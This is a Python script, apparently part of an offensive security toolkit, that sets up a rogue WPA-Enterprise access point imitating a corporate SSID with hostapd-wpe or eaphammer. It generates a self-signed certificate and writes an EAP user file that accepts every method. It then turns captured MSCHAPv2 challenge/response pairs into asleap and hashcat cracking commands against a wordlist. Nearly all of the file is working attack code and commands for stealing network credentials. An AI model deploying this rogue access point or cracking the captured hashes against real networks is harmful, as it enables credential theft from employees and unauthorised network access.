#!/usr/bin/env python3
"""offensive-wpa-enterprise - 802.1X rogue AP and MSCHAPv2 capture.

Writes a hostapd-wpe config for the corporate SSID, then converts the captured
challenge/response into hashcat's 5500 format. Enterprise Wi-Fi is the one place
where a rogue AP still beats certificate pinning, as long as the client trusts
any CA.
"""
import argparse
import os
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log

HOSTAPD_WPE = """interface={iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
auth_algs=1
wpa=1
wpa_key_mgmt=WPA-EAP
wpa_pairwise=TKIP CCMP
ieee8021x=1
eap_server=1
eap_user_file={dir}/hostapd.eap_user
ca_cert={dir}/ca.pem
server_cert={dir}/server.pem
private_key={dir}/server.key
dh_file={dir}/dh.pem
"""

EAP_USER = """* PEAP,TTLS,TLS,MD5
"t" TTLS-PAP,TTLS-CHAP,TTLS-MSCHAP,TTLS-MSCHAPV2,MSCHAPV2,MD5,GTC,TTLS,TTLS-MSCHAP "password" [2]
"""

METHODS = {
    "PEAP-MSCHAPv2": "paling umum; hostapd-wpe menangkap challenge/response -> hashcat 5500",
    "TTLS-PAP": "password dikirim plain di dalam tunnel -> langsung terlihat",
    "EAP-TLS": "sertifikat client; rogue AP gagal kecuali client trust semua CA",
    "EAP-TTLS": "mirip PEAP, tergantung metode dalam",
}


def crack_plan(user, challenge, response, wordlist):
    return [
        f"asleap -C {challenge} -R {response} -W {wordlist}",
        f"echo '{user}::::{challenge}{response}' > mschap.txt",
        f"hashcat -m 5500 mschap.txt {wordlist}",
        "# format netntlm: user::::challenge:response",
    ]


def run(a):
    log.banner("wpa enterprise")
    out = a.out or "eap-wpe"
    os.makedirs(out, exist_ok=True)
    open(os.path.join(out, "hostapd.conf"), "w").write(
        HOSTAPD_WPE.format(iface=a.iface, ssid=a.ssid, channel=a.channel, dir=out))
    open(os.path.join(out, "hostapd.eap_user"), "w").write(EAP_USER)
    log.ok(f"{out}/hostapd.conf")
    log.ok(f"{out}/hostapd.eap_user")

    log.info("sertifikat:")
    for line in (
        f"openssl req -x509 -newkey rsa:2048 -keyout {out}/server.key "
        f"-out {out}/server.pem -days 365 -nodes -subj '/CN={a.ssid}'",
        f"openssl dhparam -out {out}/dh.pem 2048",
        f"cp {out}/server.pem {out}/ca.pem   # WPE memakai cert sendiri sebagai CA",
    ):
        log.raw("    " + line)

    log.info("jalankan:")
    log.raw(f"    sudo hostapd-wpe {out}/hostapd.conf")
    log.raw(f"    # atau: sudo eaphammer -i {a.iface} --essid '{a.ssid}' "
            f"--wpa2 --captive-portal")

    print()
    log.ok("metode EAP dan hasilnya")
    for k, v in METHODS.items():
        log.raw(f"  {k:<15} {v}")

    if a.challenge and a.response:
        print()
        log.ok("crack plan dari capture")
        for line in crack_plan(a.user or "victim", a.challenge, a.response, a.wordlist):
            log.raw("    " + line)

    log.info("klien yang memvalidasi CA tidak akan menyambung; klien yang "
             "'trust all' akan")
    if a.evidence:
        log.save(a.evidence, "wpe-config.txt", HOSTAPD_WPE.format(
            iface=a.iface, ssid=a.ssid, channel=a.channel, dir=out))
    return 0


def add_args(p):
    p.add_argument("--ssid", default="CorpWiFi")
    p.add_argument("--iface", default="wlan1")
    p.add_argument("--channel", default="6")
    p.add_argument("--out", default="")
    p.add_argument("--user", default="")
    p.add_argument("--challenge", default="")
    p.add_argument("--response", default="")
    p.add_argument("--wordlist", default="rockyou.txt")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="wpa_enterprise", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
